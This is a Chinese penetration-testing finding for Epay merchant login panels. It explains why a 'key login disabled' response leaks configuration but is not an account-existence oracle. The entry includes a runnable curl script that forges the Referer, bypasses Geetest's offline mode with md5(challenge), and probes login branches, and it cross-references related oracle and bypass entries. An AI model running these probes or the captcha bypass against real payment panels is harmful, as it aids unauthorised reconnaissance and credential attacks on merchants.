# Epay 商户端 /user/ajax.php?act=login 的「未开启密钥登录」分支：零凭据策略回显 + 伪存在性 oracle 陷阱

## 0. 一句话

商户端登录接口在**用户名/口令比对之前**先按 `user` 字段形态分流：`user` 为纯数字（任意随机数亦可）时走「商户ID+密钥」登录分支，
若实例已关闭该方式，直接回 `{"code":-1,"msg":"未开启密钥登录，请使用账号密码登录！"}`（74B），**不需要任何有效凭据**。
该响应与账号是否存在无关（随机 999999 与疑似真实商户号 1000 逐字节相同），因此**不能当作 pid / 账号存在性 oracle**。

## 1. 前置条件

- 目标为 Epay / 彩虹易支付系 PHP 面板（含白标变体），`/user/login.php` 与 `/user/ajax.php` 可达。
- 请求头必须带**同域** `Referer`（+ `Origin` 更稳）：`checkRefererHost()` 只比对 `parse_url(Referer)['host'] === HTTP_HOST`，可自填。
- `csrf_token` 必须与当前 `PHPSESSID` 同一会话（从 `/user/login.php` 页面隐藏字段现取）。
- 若实例开启 Geetest：需先取 challenge；offline 降级形态下 `validate = md5(challenge)`、`seccode = validate|任意串`
  （详见同族条目 `epay-merchant-geetest-offline-no-server-validation`）。
- `curl --noproxy '*'` 直连（走平台/本机代理会 TLS EOF 或改写响应体 = 全阴性假结论）；桌面 Chrome UA；串行间隔 ≥3s。

## 2. 四步复现

```bash
H='https://<epay-host>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
C=(--noproxy '*' -sk -m 30 -A "$UA")

# ① 建会话 + 现取 csrf_token
curl "${C[@]}" -c cj.txt "$H/user/login.php" -o lg.html
CSRF=$(grep -oE 'name="csrf_token" value="[0-9a-f]{32}"' lg.html | head -1 | grep -oE '[0-9a-f]{32}')

# ② 取 Geetest challenge（必须带同域 Referer）
curl "${C[@]}" -H "Referer: $H/user/login.php" \
  "$H/user/ajax.php?act=captcha&t=$(date +%s)" -o ch.json
CH=$(python3 -c 'import json;print(json.load(open("ch.json"))["challenge"])')
VAL=$(printf '%s' "$CH" | md5sum | cut -d' ' -f1)   # offline 降级的 validate 公式

# ③ 提交：仅换 user 做三档对照
post() {
  curl "${C[@]}" -b cj.txt \
    -H "Referer: $H/user/login.php" -H "Origin: $H" -H 'X-Requested-With: XMLHttpRequest' \
    --data-urlencode "user=$1" --data-urlencode "pass=$2" --data "type=1" \
    --data-urlencode "csrf_token=$CSRF" \
    --data-urlencode "geetest_challenge=$CH" \
    --data-urlencode "geetest_validate=$VAL" \
    --data-urlencode "geetest_seccode=$VAL|jordan" \
    -w '\n[%{http_code} %{size_download}B]\n' \
    "$H/user/ajax.php?act=login"
  sleep 3
}
post 'admin'  'zz_probe_wrong'   # 非纯数字 → 口令校验分支
post '999999' 'zz_probe_wrong'   # 纯数字随机
post '1000'   'zz_probe_wrong'   # 疑似真实商户号（对照）
```

## 3. 判据表（本族实测档位）

| 请求 | 响应 | 含义 |
|---|---|---|
| `user=admin`（非纯数字）+ 错口令 | 200 / 80B `{"code":-1,"msg":"用户名或密码不正确！"}` | 进入用户名/口令比对分支（**仍不证明账号存在**） |
| `user=<任意纯数字，如 999999>` | 200 / 74B `{"code":-1,"msg":"未开启密钥登录，请使用账号密码登录！"}` | 命中「商户ID+密钥」分支且该方式被关闭 ⇒ **配置状态泄露** |
| `user=<疑似真实商户号，如 1000>` | 200 / 74B，与上一行**逐字节相同** | ⇒ **不是存在性 oracle** |
| `user=1000&type=2` | 200 / 74B 同 | 由入参形态/type 触发，与账号无关 |
| 不带 geetest 三字段 | 200 / 50B `{"code":-1,"msg":"验证失败，请重新验证"}` | 验证码前置门未过（50B 恰好证明校验确实在工作） |

字节数 50 / 74 / 80 三态二分明确。**只有 50B 是"未越闸"；74B 与 80B 都是越过验证码门之后的业务分支。**

## 4. 为什么这是陷阱（必须钉死）

- 74B 的触发条件是 `user` 的**形态**（纯数字），不是"这个 pid 存在"。随机数 999999 与疑似真实商户号 1000 响应逐字节相同，
  说明服务端在查商户表**之前**就先判断了登录方式开关。
- 把 74B 当"存在性 oracle"会直接错判 `pid=1000` 是真实商户账号，进而污染后续弱口令 / 密钥验证的打击面结论 —— 本轮就出现过这个误判风险。
- 反向也要小心：80B `用户名或密码不正确` 只说明进入了口令比对分支，**不能**证明账号存在。
  本族真正可用的存在性 oracle 在别的端点：`act=findpwd`（见 `epay-merchant-findpwd-account-existence-oracle`）
  或网关 `/api.php` 的 pid 判断先于验签（见 `pay-ai-airdrop-api-php-merchant-pid-existence-oracle` 等）。
- 判定一个响应能不能当 oracle，最低要求是"随机值 vs 疑似真实值"两发对照且**可分**；逐字节相同即当场否掉。

## 5. 增量与影响边界（定级 low）

- 增量：零凭据确认 `login_key = false`（该实例禁用了「商户ID+密钥」登录方式）这一**配置事实**。
- 该开关在 `act=sysinfo` 的约 628B 配置聚合里本来就会下发（见 `epay-user-ajax-sysinfo-qrcode-referer-only-gate`），
  所以本条的信息增量有限，主要价值是**判据纠错**而不是数据获取。
- 不泄露：订单、商户 KEY / 私钥、账号列表。
- 未取得：任何商户会话、任何订单数据；未提交回调、未建单、未付款。
- 若某实例 `login_key = true`，同一请求会进入密钥校验分支（响应形态不同），此时本条不成立，需重新做三态对照。

## 6. 阴性对照清单（缺一发结论不成立）

1. 不带 Referer → 应为 12B `{"code":403}`（证明 Referer 门存在，且被越过的是这道门）。
2. 不带 geetest 三字段 → 50B `验证失败，请重新验证`（证明 74B 不是"没校验"）。
3. `user=admin` → 80B（证明非纯数字走另一分支）。
4. 随机纯数字 vs 疑似真实 pid → **逐字节相同**（本条的核心否定证据）。

## 7. 失败时的常见原因

1. **csrf_token 与 PHPSESSID 不同源**：先 GET `login.php` 再 POST，别复用旧页面的 token。
2. **Referer 缺失 / 异域**：落到 12B `{"code":403}`，容易被误读成"端点不通"（403 恰恰说明端点存在并进了门控分支）。
3. **取 challenge 时没带 Referer**，或 validate 公式用错 → 50B。
4. **走平台代理**：响应被改写，可能永远看不到 74B。
5. **把 80B 当"账号存在"**：本类端点第二常见的误判。
6. 响应体积随版本/白标定制浮动，判据应看 `msg` 文案 + 三态相对关系，别死记字节数。